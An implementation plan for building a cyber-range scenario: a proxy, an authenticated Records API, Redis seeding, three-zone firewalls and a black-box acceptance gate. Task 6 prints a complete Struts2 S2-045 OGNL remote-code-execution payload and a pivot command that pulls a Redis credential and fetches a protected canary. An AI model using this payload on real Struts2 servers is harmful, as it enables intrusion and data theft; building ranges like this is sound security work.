# Campus Records Wiring (配通) Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Complete the `campus-records` attack chain (Edge proxy → Struts2 → Redis → Records → Canary) and add a black-box acceptance gate that proves the chain and the three-zone ingress isolation against a real deployment.

**Architecture:** Keep Scenario content under `scenarios/campus-records`. The Edge becomes a Python reverse proxy, Records gains Bearer auth, Redis is seeded with a generated credential, and four more per-node INPUT firewalls enforce the ingress/DMZ/internal zones on the single `campus` network. A new shell + Go e2e gate reuses `scripts/single-host/ingress-gate.sh`'s netns/WireGuard setup and drives the real S2-045 attack chain with zero Guest Exec access to the canary.

**Tech Stack:** Python (`http.server`, `http.client`), YAML Scenario Bundle, Sysbox HCL firewalls, Ansible initialization, Go e2e test, shell gate driver.

## Global Constraints

- The Runner recovers the canary only through the black-box path; the gate never uses Guest Exec to read the canary.
- Runtime must not depend on `references/codes/vulhub`.
- No generated plaintext (canary, `records_credential`) in HCL, YAML, logs, or Git.
- `metadata/topology.yaml` stays participant-safe.
- Egress (OUTPUT) firewall enforcement is out of scope for this milestone.
- Scenario files must not contain test files that would be packaged by `catalog.BuildBundle` (Python tests live outside `scenarios/`).

---

### Task 1: Records API Bearer Authentication

**Files:**
- Create: `tests/python/test_records_api.py`
- Modify: `scenarios/campus-records/initialization/files/records-api.py`
- Modify: `Makefile` (add a `test-scenario-python` target)

- [ ] **Step 1: Write the failing test**

Create `tests/python/test_records_api.py`:

```python
import http.client
import threading
from pathlib import Path
from http.server import HTTPServer


def test_canary_requires_bearer_credential(tmp_path):
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "records_api",
        "scenarios/campus-records/initialization/files/records-api.py",
    )
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    (tmp_path / "canary.txt").write_text("canary{secret}\n")
    (tmp_path / "credential.txt").write_text("cred{abc123}\n")
    mod.CANARY_PATH = tmp_path / "canary.txt"
    mod.CREDENTIAL_PATH = tmp_path / "credential.txt"

    server = HTTPServer(("127.0.0.1", 0), mod.Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        conn = http.client.HTTPConnection("127.0.0.1", server.server_port)

        conn.request("GET", "/api/internal/canary")
        resp = conn.getresponse()
        resp.read()
        assert resp.status == 401, f"expected 401 without credential, got {resp.status}"

        conn.request("GET", "/api/internal/canary", headers={"Authorization": "Bearer cred{abc123}"})
        resp = conn.getresponse()
        body = resp.read()
        assert resp.status == 200, f"expected 200 with credential, got {resp.status}"
        assert body == b"canary{secret}\n"

        conn.request("GET", "/health")
        resp = conn.getresponse()
        resp.read()
        assert resp.status == 200
    finally:
        server.shutdown()
```

- [ ] **Step 2: Run the test to verify it fails**

Run: `python3 -m pytest tests/python/test_records_api.py -q`
Expected: FAIL with `AttributeError: module 'records_api' has no attribute 'CREDENTIAL_PATH'`.

- [ ] **Step 3: Implement the minimal auth logic**

Replace `scenarios/campus-records/initialization/files/records-api.py` with:

```python
#!/usr/bin/env python3
import hmac
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path


CANARY_PATH = Path("/opt/cyberfield/records/canary.txt")
CREDENTIAL_PATH = Path("/opt/cyberfield/records/credential.txt")


class Handler(BaseHTTPRequestHandler):
    def _authorized(self) -> bool:
        expected = CREDENTIAL_PATH.read_text(encoding="utf-8").strip()
        header = self.headers.get("Authorization", "")
        if not header.startswith("Bearer "):
            return False
        supplied = header[len("Bearer "):]
        return hmac.compare_digest(supplied, expected)

    def do_GET(self):
        if self.path == "/health":
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"records ready\n")
            return
        if self.path == "/api/students":
            self.send_response(200)
            self.send_header("content-type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"students":[{"id":"2026001","name":"redacted"}]}\n')
            return
        if self.path == "/api/internal/canary":
            if not self._authorized():
                self.send_response(401)
                self.end_headers()
                self.wfile.write(b"unauthorized\n")
                return
            value = CANARY_PATH.read_text(encoding="utf-8").strip()
            self.send_response(200)
            self.send_header("content-type", "text/plain")
            self.end_headers()
            self.wfile.write((value + "\n").encode("utf-8"))
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, fmt, *args):
        return


if __name__ == "__main__":
    HTTPServer(("0.0.0.0", 8084), Handler).serve_forever()
```

- [ ] **Step 4: Run the test to verify it passes**

Run: `python3 -m pytest tests/python/test_records_api.py -q`
Expected: PASS (1 passed).

- [ ] **Step 5: Add a Makefile target and commit**

Add to `Makefile` under the `test-python` target:

```make
test-scenario-python:
	python3 -m pytest tests/python -q
```

Then:

```bash
git add scenarios/campus-records/initialization/files/records-api.py tests/python/test_records_api.py Makefile
git commit -m "feat: require Bearer credential on Records canary endpoint"
```

---

### Task 2: Edge Reverse Proxy

**Files:**
- Create: `tests/python/test_edge_gateway.py`
- Create: `scenarios/campus-records/initialization/files/edge-gateway.py`

> **Post-review correction:** the gateway forwards both GET and POST (the S2-045 exploit is a POST with a malicious `Content-Type` header), including the request method, body, and non-hop-by-hop headers. The code blocks below show the original GET-only version; the committed `edge-gateway.py` adds a `do_POST` and header/body forwarding via a shared `_proxy`.

- [ ] **Step 1: Write the failing test**

Create `tests/python/test_edge_gateway.py`:

```python
import importlib.util
import threading
from http.server import HTTPServer


def _load_gateway():
    spec = importlib.util.spec_from_file_location(
        "edge_gateway",
        "scenarios/campus-records/initialization/files/edge-gateway.py",
    )
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_landing_and_legacy_proxy(tmp_path):
    # A stub "portal" that returns a marker body.
    from http.server import BaseHTTPRequestHandler

    class Portal(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"portal:" + self.path.encode())

        def log_message(self, *a):
            pass

    portal = HTTPServer(("127.0.0.1", 0), Portal)
    threading.Thread(target=portal.serve_forever, daemon=True).start()

    mod = _load_gateway()
    mod.PORTAL_HOST = "127.0.0.1"
    mod.PORTAL_PORT = portal.server_port
    (tmp_path / "index.html").write_bytes(b"<h1>landing</h1>")
    mod.LANDING_PATH = tmp_path / "index.html"

    gateway = HTTPServer(("127.0.0.1", 0), mod.GatewayHandler)
    threading.Thread(target=gateway.serve_forever, daemon=True).start()

    import http.client
    try:
        conn = http.client.HTTPConnection("127.0.0.1", gateway.server_port)

        conn.request("GET", "/")
        resp = conn.getresponse()
        body = resp.read()
        assert resp.status == 200
        assert body == b"<h1>landing</h1>"

        conn.request("GET", "/legacy/orders/upload")
        resp = conn.getresponse()
        body = resp.read()
        assert resp.status == 200
        assert body == b"portal:/orders/upload"
    finally:
        gateway.shutdown()
        portal.shutdown()
```

- [ ] **Step 2: Run the test to verify it fails**

Run: `python3 -m pytest tests/python/test_edge_gateway.py -q`
Expected: FAIL with `ModuleNotFoundError` / `FileNotFoundError` (the gateway file does not exist).

- [ ] **Step 3: Implement the gateway**

Create `scenarios/campus-records/initialization/files/edge-gateway.py`:

```python
#!/usr/bin/env python3
"""Minimal HTTP gateway for the Edge node.

Serves the public landing page at ``/`` and reverse-proxies ``/legacy/*`` to the
Portal at ``http://portal:8080/``.
"""
import http.client
import http.server
import urllib.parse
from pathlib import Path

PORT = 8080
PORTAL_HOST = "portal"
PORTAL_PORT = 8080
LANDING_PATH = Path("/opt/cyberfield/edge/index.html")
LEGACY_PREFIX = "/legacy/"


class GatewayHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path in ("/", "/index.html"):
            self._serve_landing()
            return
        if self.path.startswith(LEGACY_PREFIX):
            self._proxy()
            return
        self.send_response(404)
        self.end_headers()

    def _serve_landing(self):
        body = LANDING_PATH.read_bytes()
        self.send_response(200)
        self.send_header("content-type", "text/html")
        self.send_header("content-length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _proxy(self):
        target = urllib.parse.urlparse(self.path).path[len(LEGACY_PREFIX) - 1:]
        conn = http.client.HTTPConnection(PORTAL_HOST, PORTAL_PORT, timeout=10)
        try:
            conn.request("GET", target)
            resp = conn.getresponse()
            body = resp.read()
            self.send_response(resp.status)
            for key, value in resp.getheaders():
                if key.lower() in ("connection", "transfer-encoding", "content-length"):
                    continue
                self.send_header(key, value)
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        except OSError:
            self.send_response(502)
            self.end_headers()
            self.wfile.write(b"bad gateway\n")
        finally:
            conn.close()

    def log_message(self, fmt, *args):
        return


if __name__ == "__main__":
    http.server.HTTPServer(("0.0.0.0", PORT), GatewayHandler).serve_forever()
```

- [ ] **Step 4: Run the test to verify it passes**

Run: `python3 -m pytest tests/python/test_edge_gateway.py -q`
Expected: PASS (1 passed).

- [ ] **Step 5: Commit**

```bash
git add scenarios/campus-records/initialization/files/edge-gateway.py tests/python/test_edge_gateway.py
git commit -m "feat: add Edge reverse proxy for the legacy Portal"
```

---

### Task 3: Initialization Manifest and Playbook

**Files:**
- Modify: `scenarios/campus-records/initialization/manifest.yaml`
- Modify: `scenarios/campus-records/initialization/playbook.yaml`

- [ ] **Step 1: Add the `records_credential` generated value**

Replace `scenarios/campus-records/initialization/manifest.yaml` with:

```yaml
version: 1
adapter: ansible
playbook: initialization/playbook.yaml
timeout_seconds: 900
values:
  - key: canary
    purpose: canary
    generator:
      type: random_token
      bytes: 24
      format: "canary{%s}"
    expose_as: CYBERFIELD_CANARY
  - key: records_credential
    purpose: credential
    generator:
      type: random_token
      bytes: 24
      format: "cred{%s}"
    expose_as: CYBERFIELD_RECORDS_CREDENTIAL
verifications:
  - key: canary
    type: command_digest
    node: records
    argv: [sha256sum, /opt/cyberfield/records/canary.txt]
  - key: records_credential
    type: command_digest
    node: records
    argv: [sha256sum, /opt/cyberfield/records/credential.txt]
```

- [ ] **Step 2: Add edge gateway install, Redis seed, and credential install to the playbook**

Replace `scenarios/campus-records/initialization/playbook.yaml` with:

```yaml
- hosts: edge
  gather_facts: false
  tasks:
    - name: Create Edge service directory
      ansible.builtin.file:
        path: /opt/cyberfield/edge
        state: directory
        mode: "0755"
    - name: Publish Edge landing page
      ansible.builtin.template:
        src: initialization/templates/portal-index.html.j2
        dest: /opt/cyberfield/edge/index.html
        mode: "0444"
    - name: Install Edge gateway
      ansible.builtin.copy:
        src: initialization/files/edge-gateway.py
        dest: /opt/cyberfield/edge/edge-gateway.py
        mode: "0555"
    - name: Start Edge gateway
      ansible.builtin.shell: |
        if [ -f /opt/cyberfield/edge/http.pid ]; then
          kill "$(cat /opt/cyberfield/edge/http.pid)" 2>/dev/null || true
        fi
        nohup python3 /opt/cyberfield/edge/edge-gateway.py >/opt/cyberfield/edge/http.log 2>&1 </dev/null &
        echo $! >/opt/cyberfield/edge/http.pid
      changed_when: true

- hosts: cache
  gather_facts: false
  tasks:
    - name: Seed Records service credential into Redis
      ansible.builtin.shell: |
        redis-cli -h 127.0.0.1 SET records:api:credential '{{ cyberfield_values.records_credential }}'
        redis-cli -h 127.0.0.1 SET records:students:index '["2026001"]'
      no_log: true
      changed_when: true

- hosts: records
  gather_facts: false
  tasks:
    - name: Create Records service directory
      ansible.builtin.file:
        path: /opt/cyberfield/records
        state: directory
        mode: "0750"
    - name: Install Records API
      ansible.builtin.copy:
        src: initialization/files/records-api.py
        dest: /opt/cyberfield/records/records-api.py
        mode: "0555"
    - name: Install canary value
      ansible.builtin.copy:
        content: "{{ cyberfield_values.canary }}"
        dest: /opt/cyberfield/records/canary.txt
        mode: "0400"
      no_log: true
    - name: Install Records credential
      ansible.builtin.copy:
        content: "{{ cyberfield_values.records_credential }}"
        dest: /opt/cyberfield/records/credential.txt
        mode: "0400"
      no_log: true
    - name: Start Records API
      ansible.builtin.shell: |
        if [ -f /opt/cyberfield/records/api.pid ]; then
          kill "$(cat /opt/cyberfield/records/api.pid)" 2>/dev/null || true
        fi
        nohup python3 /opt/cyberfield/records/records-api.py >/opt/cyberfield/records/api.log 2>&1 </dev/null &
        echo $! >/opt/cyberfield/records/api.pid
      changed_when: true
```

- [ ] **Step 3: Run the bundle validation test**

Run: `go test ./internal/catalog -run TestCampusRecordsScenarioBundleValidates -count=1`
Expected: PASS. If it fails, the error names the manifest field that is invalid (e.g. a bad `purpose` or a missing `verification` node).

- [ ] **Step 4: Commit**

```bash
git add scenarios/campus-records/initialization/manifest.yaml scenarios/campus-records/initialization/playbook.yaml
git commit -m "feat: seed Redis credential and install credential on Records"
```

---

### Task 4: Three-Zone Ingress Firewalls

**Files:**
- Modify: `scenarios/campus-records/topology.hcl`

- [ ] **Step 1: Add edge, portal, cache, and monitor INPUT firewalls**

Append to `scenarios/campus-records/topology.hcl` (after the existing `records_input` firewall):

```hcl
resource "sysbox_firewall" "edge_input" {
  attach_to       = sysbox_node.edge.id
  family          = "ipv4"
  default_input   = "drop"
  default_output  = "accept"
  default_forward = "accept"

  rule "allow_return" {
    direction = "input"
    protocol  = "all"
    states    = ["established", "related"]
    verdict   = "accept"
  }

  rule "allow_public_gateway" {
    direction         = "input"
    protocol          = "tcp"
    source_cidrs      = ["0.0.0.0/0"]
    destination_ports = ["8080"]
    states            = ["new"]
    verdict           = "accept"
  }
}

resource "sysbox_firewall" "portal_input" {
  attach_to       = sysbox_node.portal.id
  family          = "ipv4"
  default_input   = "drop"
  default_output  = "accept"
  default_forward = "accept"

  rule "allow_return" {
    direction = "input"
    protocol  = "all"
    states    = ["established", "related"]
    verdict   = "accept"
  }

  rule "allow_portal_from_edge" {
    direction         = "input"
    protocol          = "tcp"
    source_cidrs      = ["127.0.0.0/8", "${CYBERFIELD_INSTANCE_HOST_10}/32"]
    destination_ports = ["8080"]
    states            = ["new"]
    verdict           = "accept"
  }
}

resource "sysbox_firewall" "cache_input" {
  attach_to       = sysbox_node.cache.id
  family          = "ipv4"
  default_input   = "drop"
  default_output  = "accept"
  default_forward = "accept"

  rule "allow_return" {
    direction = "input"
    protocol  = "all"
    states    = ["established", "related"]
    verdict   = "accept"
  }

  rule "allow_cache_from_portal" {
    direction         = "input"
    protocol          = "tcp"
    source_cidrs      = ["127.0.0.0/8", "${CYBERFIELD_INSTANCE_HOST_20}/32"]
    destination_ports = ["6379"]
    states            = ["new"]
    verdict           = "accept"
  }
}

resource "sysbox_firewall" "monitor_input" {
  attach_to       = sysbox_node.monitor.id
  family          = "ipv4"
  default_input   = "drop"
  default_output  = "accept"
  default_forward = "accept"

  rule "allow_return" {
    direction = "input"
    protocol  = "all"
    states    = ["established", "related"]
    verdict   = "accept"
  }

  rule "allow_monitor_from_portal" {
    direction         = "input"
    protocol          = "tcp"
    source_cidrs      = ["127.0.0.0/8", "${CYBERFIELD_INSTANCE_HOST_20}/32"]
    destination_ports = ["3000"]
    states            = ["new"]
    verdict           = "accept"
  }
}
```

Note: the edge firewall admits the public entry from any source (`0.0.0.0/0` on 8080). Internal nodes admit only sandbox-CIDR peers, so the Runner's out-of-network WireGuard source is rejected by construction; no runner-pool CIDR appears anywhere.

- [ ] **Step 2: Run the topology and bundle validation**

Run: `go test ./internal/catalog -run 'TopologyNetwork|CampusRecordsScenarioBundle' -count=1`
Expected: PASS (the render test and the bundle-validates test).

- [ ] **Step 3: Commit**

```bash
git add scenarios/campus-records/topology.hcl
git commit -m "feat: enforce three-zone ingress isolation with per-node firewalls"
```

---

### Task 5: Verification Checks

**Files:**
- Modify: `scenarios/campus-records/verification/services.yaml`

- [ ] **Step 1: Replace the portal placeholder probe and extend allow/deny checks**

Replace `scenarios/campus-records/verification/services.yaml` with:

```yaml
version: 1
service_checks:
  - name: edge-local
    node: edge
    argv: [/usr/bin/curl, --fail, --silent, http://127.0.0.1:8080/]
    expected_exit_code: 0
    timeout_seconds: 10
  - name: portal-local
    node: portal
    argv: [/usr/bin/curl, --fail, --silent, http://127.0.0.1:8080/]
    expected_exit_code: 0
    timeout_seconds: 10
  - name: cache-local
    node: cache
    argv: [/bin/sh, -c, "redis-cli -h 127.0.0.1 PING"]
    expected_exit_code: 0
    timeout_seconds: 10
  - name: monitor-local
    node: monitor
    argv: [/usr/bin/curl, --fail, --silent, http://127.0.0.1:3000/]
    expected_exit_code: 0
    timeout_seconds: 10
  - name: records-local
    node: records
    argv: [/usr/bin/curl, --fail, --silent, http://127.0.0.1:8084/health]
    expected_exit_code: 0
    timeout_seconds: 10
network_checks:
  - name: edge-to-portal-allow
    source_node: edge
    target_node: portal
    target_service: portal-local
    expectation: allow
    port: 8080
    path: /
    timeout_seconds: 10
  - name: portal-to-records-allow
    source_node: portal
    target_node: records
    target_service: records-local
    expectation: allow
    port: 8084
    path: /health
    timeout_seconds: 10
  - name: edge-to-records-denied
    source_node: edge
    target_node: records
    target_service: records-local
    expectation: deny
    port: 8084
    path: /health
    timeout_seconds: 10
    deny_reason: timeout
  - name: records-loopback
    source_node: records
    target_node: records
    target_service: records-local
    expectation: allow
    port: 8084
    path: /health
    timeout_seconds: 10
```

Note: `internal/scenarioverify/verifier.go` implements network checks with a fixed HTTP `curl` probe (`httpProbeArgv`), so cross-node checks are expressible only against HTTP services. Redis (6379) and Grafana (3000) cross-node allow/deny checks are therefore omitted from `services.yaml`: the Redis service is verified by the `cache-local` loopback check, and portal-to-cache reachability is proven end-to-end by the acceptance gate's attack chain (the chain reads Redis from Portal). Grafana is the optional branch and is not asserted here.

- [ ] **Step 2: Run the bundle validation**

Run: `go test ./internal/catalog -run TestCampusRecordsScenarioBundleValidates -count=1`
Expected: PASS.

- [ ] **Step 3: Commit**

```bash
git add scenarios/campus-records/verification/services.yaml
git commit -m "feat: extend readiness allow/deny checks for three zones"
```

---

### Task 6: Black-Box Acceptance Gate

**Files:**
- Create: `scripts/pilot/campus-records-e2e.sh`
- Create: `tests/e2e/campus_records_test.go`
- Modify: `Makefile` (add `campus-records-e2e` target, wire into `pilot-gate`)

> **Post-implementation corrections:** (1) `internal/competition/service.go` `BeginPreparation` hard-requires exactly 2 teams × 2 challenges (`ExpectedItems = 4`); a literal "one team, one challenge" is rejected, so the gate creates 2×2 (both challenges referencing the campus-records revision) and exercises one Sandbox. (2) The Edge gateway serves on port **8080**, not 80.

This task is integration: the gate runs against a real Sysbox deployment (`CYBERFIELD_API_URL`, `CYBERFIELD_ADMIN_TOKEN`, `CYBERFIELD_SYSBOX_*`). The lifecycle and teardown follow `tests/e2e/competition_pilot_test.go`; the netns + WireGuard + isolation follow `scripts/single-host/ingress-gate.sh`. The attack chain is the only genuinely new logic.

- [ ] **Step 1: Write the Go gate test (lifecycle + teardown + zero-residual)**

Create `tests/e2e/campus_records_test.go` in package `e2e_test` with
`func TestCampusRecordsBlackBoxGate(t *testing.T)`, mirroring
`competition_pilot_test.go`'s `pilotAPI` helpers. It must:

1. `publishBundle(ctx, "campus-records", filepath.Join("..", "..", "scenarios", "campus-records"))`.
2. Create a minimal Competition (one team, one challenge) via `POST /v1/admin/competitions` + `/teams` + `/challenges`, freeze, preflight, prepare; wait for the single Sandbox `ready`.
3. `POST /v1/sandboxes/{sandbox}/access-leases` and download the single-use profile (mirror `ingress-gate.sh`'s `download_profile_once`); write the profile path and Sandbox ID to a temp file for the shell driver.
4. After the shell driver completes the attack + isolation, `POST /v1/access-leases/{lease}/revoke`, `POST /v1/sandboxes/{sandbox}/destroy`, and `POST /v1/admin/competitions/{id}/archive` with `clean: true`.
5. Assert zero residual: `GET /v1/sandboxes/{sandbox}` returns `destroyed`; the Sysbox topology resource returns 404 (mirror `single-host/destroy-gate.sh`'s topology check); `GET /v1/access-leases/{lease}` is `revoked`.

The test is gated on `os.Getenv("CYBERFIELD_CAMPUS_RECORDS_E2E") == "1"` and skips otherwise, matching `TestCompetitionPilotPublicAPILifecycle`.

- [ ] **Step 2: Write the shell gate driver (netns + WireGuard + attack + isolation)**

Create `scripts/pilot/campus-records-e2e.sh` with `set -eu`, sourcing `scripts/pilot/common.sh`. It must, in order:

1. Require root and the `curl jq ip python3 wg wg-quick` commands (mirror `ingress-gate.sh`).
2. Read the Sandbox ID and profile path produced by the Go test in Step 1.
3. Create the Runner netns + veth + `wg-quick up` exactly as `ingress-gate.sh` lines 109-117 (no peer Sandbox leg).
4. Reachability: `ip netns exec "$ns" curl -fsS http://<target-cidr>.10/` (the Edge landing page).
5. Isolation: `ip netns exec "$ns" curl http://<cidr>.20:8080/`, `http://<cidr>.30:6379/`, `http://<cidr>.40:3000/`, `http://<cidr>.50:8084/health` each must fail (connection refused/timeout).
6. Attack chain (see Step 3) to recover the canary from the Runner side.
7. Assert the recovered canary: pipe the response through a `canary{...}` format check, and compare its `sha256sum` to the initialization digest from `GET /v1/sandboxes/{sandbox}` (`jq -r '.initialization.generated_values[] | select(.purpose=="canary") | .digest'`). On mismatch, fail.
8. Cleanup (trap): `wg-quick down`, delete netns/veth, remove temp files.

- [ ] **Step 3: Encode the S2-045 attack chain**

The Runner sends the S2-045 OGNL payload through Edge (`/legacy/` → Portal) to execute a pivot command on Portal that reads the Redis credential and calls the protected Records endpoint. Two sub-steps, in order:

1. **Confirm the vulnerable path + basic OGNL evaluation** against the running image using the vulhub PoC (from `references/codes/vulhub/struts2/s2-045/README.md`): a `POST` to `/legacy/` (proxied to Portal `/`) with `Content-Type: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('vulhub',233*233)}.multipart/form-data`, asserting the response carries the `vulhub: 54289` header.
2. **Run the full RCE payload** with `#cmd` set to a pivot command. The pivot command (first confirmed against the Portal image's toolset — `curl`, `python3`, or `redis-cli`) is:

```sh
cred=$(redis-cli -h cache -p 6379 GET records:api:credential 2>/dev/null || python3 -c 'import socket; s=socket.create_connection(("cache",6379)); s.sendall(b"GET records:api:credential\r\n"); print(s.recv(1024).decode().splitlines()[-1])'); curl -s -H "Authorization: Bearer $cred" http://records:8084/api/internal/canary
```

The OGNL payload wraps this command in `ProcessBuilder` and copies the command's stdout into the HTTP response body:

```
%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='<PIVOT_CMD>').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

This payload is a known constant; do not hand-edit it. The only variable is `<PIVOT_CMD>` (URL-encoded when placed in the `Content-Type` header). If the full payload fails against the mirrored image, fall back to the sub-step 1 header probe to at least prove OGNL evaluation, and record the pivot failure as a diagnosis line — but the gate only passes when the canary is actually recovered.

- [ ] **Step 4: Wire the target into the Makefile and gate chain**

Add to `Makefile`:

```make
campus-records-e2e:
	sh scripts/pilot/campus-records-e2e.sh
```

And add `sh scripts/pilot/campus-records-e2e.sh` to the `pilot-gate` target (and to the `sh -n` syntax-check list).

- [ ] **Step 5: Syntax-check and unit-run the gate's non-network parts**

Run: `sh -n scripts/pilot/campus-records-e2e.sh`
Expected: no output (syntax OK).

Run: `go test ./tests/e2e -run TestCampusRecordsBlackBoxGate -count=1`
Expected: PASS (skipped — the gate test `t.Skip`s without `CYBERFIELD_CAMPUS_RECORDS_E2E=1`).

- [ ] **Step 6: Commit**

```bash
git add scripts/pilot/campus-records-e2e.sh tests/e2e/campus_records_test.go Makefile
git commit -m "feat: add campus-records black-box acceptance gate"
```

---

### Task 7: Final Verification Gate

**Files:** none (verification only).

- [ ] **Step 1: Focused unit tests**

Run: `go test ./internal/catalog ./internal/transport/httpapi -count=1`
Expected: PASS.

- [ ] **Step 2: Scenario Python tests**

Run: `python3 -m pytest tests/python -q`
Expected: PASS (2 passed).

- [ ] **Step 3: Scenario bundle validation**

Run: `go test ./internal/catalog -run TestCampusRecordsScenarioBundleValidates -count=1`
Expected: PASS.

- [ ] **Step 4: Full short test suite**

Run: `go test ./... -count=1`
Expected: PASS (the e2e gate tests skip without their env gate).

- [ ] **Step 5: Diff hygiene**

Run: `git diff --check`
Expected: no output.

- [ ] **Step 6: Report real-deployment prerequisites**

Record that the remaining acceptance (Tasks 6 steps 1-3 against a live Sysbox host) requires `CYBERFIELD_API_URL`, `CYBERFIELD_ADMIN_TOKEN`, `CYBERFIELD_SYSBOX_HEALTH_URL`, `CYBERFIELD_SYSBOX_TOKEN`, `CYBERFIELD_SYSBOX_AGENT_ID`, and root privileges for the Runner netns. These are the preconditions for the final "真实部署验收" run, which is a separate operation from this plan's code changes.
